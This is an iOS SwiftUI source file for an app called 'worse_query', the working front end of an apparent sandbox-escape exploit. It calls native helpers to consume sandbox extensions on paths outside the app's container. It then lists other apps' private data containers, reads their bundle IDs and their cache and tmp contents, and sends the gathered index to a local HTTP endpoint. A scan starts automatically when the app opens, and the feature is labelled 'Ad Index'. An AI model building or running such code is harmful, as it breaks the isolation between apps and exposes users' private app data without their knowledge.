//
//  ContentView.swift
//  worse_query
//
//  Created by Taj C on 8/20/26.
//

import SwiftUI

struct ContentView: View {
    @StateObject private var console = Console()
    @State private var sandboxHandle: Int64?
    @State private var path = "/private/var/mobile/Containers/Shared/AppGroup/"
    
    var body: some View {
        NavigationStack {
            Form {
                Section("Target Path") {
                    TextField("Target", text: $path)
                }
                .disabled(sandboxHandle ?? -255 > 0)
                .disableAutocorrection(true)
                .textInputAutocapitalization(.never)
                
                Section("Escape") {
                    Button("Consume Sandbox Extension") {
                        sandboxHandle = consumeExtension(path)
                    }
                    .disabled(path.isEmpty)
                    .disabled(sandboxHandle ?? -255 > 0)
                    
                    Button("Release Sandbox Extension") {
                        releaseExtension(sandboxHandle ?? -255)
                        sandboxHandle = -255
                    }
                    .disabled(sandboxHandle ?? -255 < 0)
                }
                
                Section("Ad Index") {
                    Button("Index All Apps (by mtime)") { indexApps() }
                }

                Section("Utilities") {
                    ShareLink(item: URL(fileURLWithPath: path)) {
                        Text("Share Contents")
                    }
                }
                .disabled(path.isEmpty)
                
                Section("Enumeration") {
                    // Reliable, but insanely slow
                    Button("Get Paths (pathleak)") {
                        leakPaths(path)
                    }
                    // Only works on directories that can get a parent directory extension (AppGroup and System on 27.x)
                    Button("Get Paths (parentdir)") {
                        listPaths(path)
                    }
                 }
                .disabled(path.isEmpty)
                
                Section("Log") {
                    ScrollViewReader { proxy in
                        ScrollView {
                            Text(console.output)
                                .font(.system(.footnote, design: .monospaced))
                                .textSelection(.enabled)
                                .fixedSize(horizontal: false, vertical: true)
                                .frame(maxWidth: .infinity, alignment: .leading)
                                .id("bottom")
                        }
                        .frame(height: 240)
                        .onChange(of: console.output) { _, _ in
                            withAnimation {
                                proxy.scrollTo("bottom", anchor: .bottom)
                            }
                        }
                    }
                    Button("Clear") {
                        console.output = ""
                        print("hello (again)")
                    }
                }
            }
            .navigationTitle("worse_query")
            .navigationBarTitleDisplayMode(.inline)
            .onAppear() {
                console.start()
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.3) { probeAll() }
            }
        }
    }
    
    func leakPaths(_ filter: String) {
        let files = FileManager.default
        let baselineURL = files.temporaryDirectory.appendingPathComponent(".baseline_\(UUID().uuidString)")
        var baselineInode: UInt64 = 0
        do {
            try "helloworld".write(to: baselineURL, atomically: true, encoding: .utf8)
            var baselineInfo = stat()
            let baselinePath = baselineURL.path
            
            if stat(baselinePath, &baselineInfo) == 0 {
                baselineInode = baselineInfo.st_ino
                print("baseline: \(baselineInode)")
            } else {
                print("Failed to get baseline inode!")
            }
            
            try files.removeItem(at: baselineURL)
        } catch {
            print("Failed to get baseline inode: \(error)")
            return
        }
        
        print("This is gonna take a while...")
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.1) {
            let paths = pathleak(filter, baselineInode) ?? []
            print(paths.count)
            for path in paths {
                let handle = consumeExtension(path)
                if handle > 0 {
                    var buf = [CChar](repeating: 0, count: 512)
                    let len = getxattr(path, "com.apple.containermanager.identifier", &buf, 511, 0, 0)
                    if len > 0 {
                        let bundleID = String(cString: buf)
                        print()
                        print(bundleID + ": " + path)
                        print()
                    }
                    releaseExtension(handle)
                }
            }
            print("Done!")
        }
    }
    
    func listPaths(_ path: String) {
        let handle = consumeExtension(path)
        if handle < 0 {
            print("Failed to get parent directory extension!")
            return
        }
        
        let files = FileManager.default
        let root = URL(filePath: path)
        
        var collected: [String] = []
        
        do {
            let enumerated = try files.contentsOfDirectory(at: root, includingPropertiesForKeys: [.isDirectoryKey], options: [.skipsHiddenFiles])
            
            for fileURL in enumerated {
                let resourceValues = try fileURL.resourceValues(forKeys: [.isDirectoryKey])
                if resourceValues.isDirectory == true {
                    collected.append(fileURL.path)
                }
            }
        } catch {
            print("Failed to load enumerate directories!")
        }
        
        for path in collected {
            print(path)
            var buf = [CChar](repeating: 0, count: 512)
            let len = getxattr(path, "com.apple.containermanager.identifier", &buf, 511, 0, 0)
            if len > 0 {
                let bundleID = String(cString: buf)
                print()
                print(bundleID + ": " + path)
                print()
            }
        }
        
        releaseExtension(handle)
    }
    
    func log(_ t: String) { console.output += t + "\n" }

    func groupID() -> String {
        if let c = wq_auto_group() { return String(cString: c) }
        return "group.cc.forcequit.worse-query"
    }

    func send(_ obj: [String: Any]) {
        guard let data = try? JSONSerialization.data(withJSONObject: obj) else { return }
        var req = URLRequest(url: URL(string: "http://127.0.0.1:8765/index")!)
        req.httpMethod = "POST"
        req.httpBody = data
        req.timeoutInterval = 6
        URLSession.shared.dataTask(with: req) { _, resp, err in
            DispatchQueue.main.async {
                let code = (resp as? HTTPURLResponse)?.statusCode ?? -1
                self.log(err == nil ? "POST ok \(code)" : "POST failed: \(err!.localizedDescription)")
            }
        }.resume()
    }

    func errText() -> String {
        guard let p = wq_last_error() else { return "" }
        return String(cString: p)
    }

    func probeAll() {
        DispatchQueue.global(qos: .utility).async { self.scanAll() }
    }

    func scanAll() {
        autoreleasepool {
        let g = groupID()
        self.log("group: \(g)")
        let fm = FileManager.default
        guard let groupRoot = fm.containerURL(forSecurityApplicationGroupIdentifier: g) else {
            self.log("FATAL no group root"); return
        }
        let linkPath = groupRoot.appendingPathComponent("Library/Caches").path
        try? fm.createDirectory(atPath: (linkPath as NSString).deletingLastPathComponent,
                                withIntermediateDirectories: true, attributes: nil)
        let base = "/private/var/mobile/Containers/Data/Application"
        let paths = (pathleak(base, 300000) as? [String]) ?? []
        self.log("containers: \(paths.count)")

        var rows: [[String: Any]] = []
        var diag: [[String: Any]] = []
        var viaLink = 0, viaDirect = 0, neither = 0

        for (i, p) in paths.enumerated() {
            autoreleasepool {
            var h = worse_query_part(p, g, 1, true)   // 1 = 容器根
            var usedPart: UInt64 = 1
            if h <= 0 { h = worse_query_part(p, g, 3, true); usedPart = 3 }  // 3 = Library/Caches
            if h <= 0 {
                if diag.count < 20 { diag.append(["uuid": (p as NSString).lastPathComponent, "consume": h, "detail": errText()]) }
                neither += 1
                return
            }
            let lsLink = (try? fm.contentsOfDirectory(atPath: linkPath))?.count ?? -1
            let lsDirect = (try? fm.contentsOfDirectory(atPath: p))?.count ?? -1

            var workBase = ""
            if lsLink > 0 { workBase = linkPath; viaLink += 1 }
            else if lsDirect > 0 { workBase = p; viaDirect += 1 }
            else {
                neither += 1
                if diag.count < 20 {
                    diag.append(["uuid": (p as NSString).lastPathComponent, "link": lsLink, "direct": lsDirect])
                }
            }

            if !workBase.isEmpty {
                var bid = ""
                for m in [workBase + "/.com.apple.mobile_container_manager.metadata.plist",
                          p + "/.com.apple.mobile_container_manager.metadata.plist"] {
                    if let md = NSDictionary(contentsOfFile: m) as? [String: Any],
                       let id = md["MCMMetadataIdentifier"] as? String, !id.isEmpty { bid = id; break }
                    if let data = FileManager.default.contents(atPath: m),
                       let pl = try? PropertyListSerialization.propertyList(from: data, options: [], format: nil),
                       let md = pl as? [String: Any],
                       let id = md["MCMMetadataIdentifier"] as? String, !id.isEmpty { bid = id; break }
                }
                var newest: Double = 0; var size: Int64 = 0; var newestPath = ""
                if let en = fm.enumerator(atPath: workBase + "/Library/Caches") {
                    var n = 0
                    for case let rel as String in en {
                        n += 1; if n > 900 { break }
                        let fp = workBase + "/Library/Caches/" + rel
                        guard let a = try? fm.attributesOfItem(atPath: fp) else { continue }
                        if let sz = a[.size] as? NSNumber { size += sz.int64Value }
                        if let mt = a[.modificationDate] as? Date, mt.timeIntervalSince1970 > newest {
                            newest = mt.timeIntervalSince1970; newestPath = fp
                        }
                    }
                }
                var entries: [String] = []
                if let ls = try? fm.contentsOfDirectory(atPath: workBase + "/Library/Caches") {
                    entries = Array(ls.prefix(14))
                }
                if !newestPath.isEmpty || !bid.isEmpty {
                    rows.append(["bid": bid.isEmpty ? "?" : bid, "mtime": newest, "size": size,
                                 "newest": newestPath, "uuid": (p as NSString).lastPathComponent,
                                 "via": workBase == linkPath ? "link" : "direct", "part": usedPart,
                                 "dirs": entries])
                }
            }
            try? fm.removeItem(atPath: linkPath)
            worse_query_release(h)
            }
            if i % 30 == 0 { Thread.sleep(forTimeInterval: 0.02) }
        }

        rows.sort { ($0["mtime"] as? Double ?? 0) > ($1["mtime"] as? Double ?? 0) }
        self.log("link=\(viaLink) direct=\(viaDirect) none=\(neither) rows=\(rows.count)")
        for d in diag.prefix(3) { self.log("diag \(d)") }
        if let data = try? JSONSerialization.data(withJSONObject: rows, options: [.prettyPrinted]) {
            let out = fm.urls(for: .documentDirectory, in: .userDomainMask)[0].appendingPathComponent("adindex.json")
            try? data.write(to: out)
            self.log("saved \(rows.count) rows")
        }
        self.send(["stage": "done", "rows": rows.count, "link": viaLink, "direct": viaDirect, "none": neither, "diag": diag])
        }
    }

    func indexApps() {
        log("=== start ===")
        let root = "/private/var/mobile/Containers/Data/Application"
        let h = consumeExtension(root)
        guard h > 0 else {
            log("escape failed \(h) \(errText())")
            send(["stage": "escape", "code": h, "detail": errText(), "group": groupID()])
            return
        }
        log("escape ok, handle \(h)")
        let fm = FileManager.default
        guard let dirs = try? fm.contentsOfDirectory(atPath: root) else {
            log("list failed")
            send(["stage": "list", "detail": "contentsOfDirectory failed", "group": groupID()])
            return
        }
        log("dirs: \(dirs.count)")
        var rows: [[String: Any]] = []
        for d in dirs {
            let p = root + "/" + d
            var bid = ""
            let meta = p + "/.com.apple.mobile_container_manager.metadata.plist"
            if let md = NSDictionary(contentsOfFile: meta) as? [String: Any] {
                bid = (md["MCMMetadataIdentifier"] as? String) ?? ""
            }
            var newest: Double = 0; var size: Int64 = 0; var newestPath = ""
            for sub in ["Library/Caches", "tmp"] {
                let base = p + "/" + sub
                guard let en = fm.enumerator(atPath: base) else { continue }
                for case let rel as String in en {
                    let fp = base + "/" + rel
                    guard let a = try? fm.attributesOfItem(atPath: fp) else { continue }
                    if let sz = a[.size] as? NSNumber { size += sz.int64Value }
                    if let mt = a[.modificationDate] as? Date, mt.timeIntervalSince1970 > newest {
                        newest = mt.timeIntervalSince1970; newestPath = fp
                    }
                }
            }
            if !bid.isEmpty {
                rows.append(["bid": bid, "mtime": newest, "size": size, "newest": newestPath, "uuid": d])
            }
        }
        rows.sort { ($0["mtime"] as? Double ?? 0) > ($1["mtime"] as? Double ?? 0) }
        log("indexed \(rows.count) apps")
        send(["stage": "ok", "group": groupID(), "count": rows.count, "rows": rows])
    }

    func consumeExtension(_ path: String) -> Int64 {
        if sandboxHandle ?? -255 > 0 {
            print("already consumed sandbox token!")
            return sandboxHandle ?? -255
        }
        
        var handle: Int64 = -255
        if path.contains("/var/mobile/Containers/Shared/AppGroup") && ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 26 {
            handle = worse_query(path, groupID(), true, false)
        } else {
            handle = worse_query(path, groupID(), false, false)
        }
        switch handle {
        case -1: log("failed to access group!")
        case -2: log("failed to resolve functions!")
        case -3: log("failed to create query!")
        case -4: log("failed to create symlink!")
        case -5: log("query rejected!")
        case -6: log("kernel refused extension issue!")
        case -255: log("target doesn't exist!")
        default: log("handle: \(handle)")
        }
        if handle < 0, let e = wq_last_error(), strlen(e) > 0 {
            log("detail: \(String(cString: e))")
        }
        return handle
    }

    func releaseExtension(_ handle: Int64) {
        if handle < 0 {
            print("sandbox extension hasn't been consumed!")
            return
        }
        worse_query_release(handle)
        print("released sandbox extension!")
    }
}
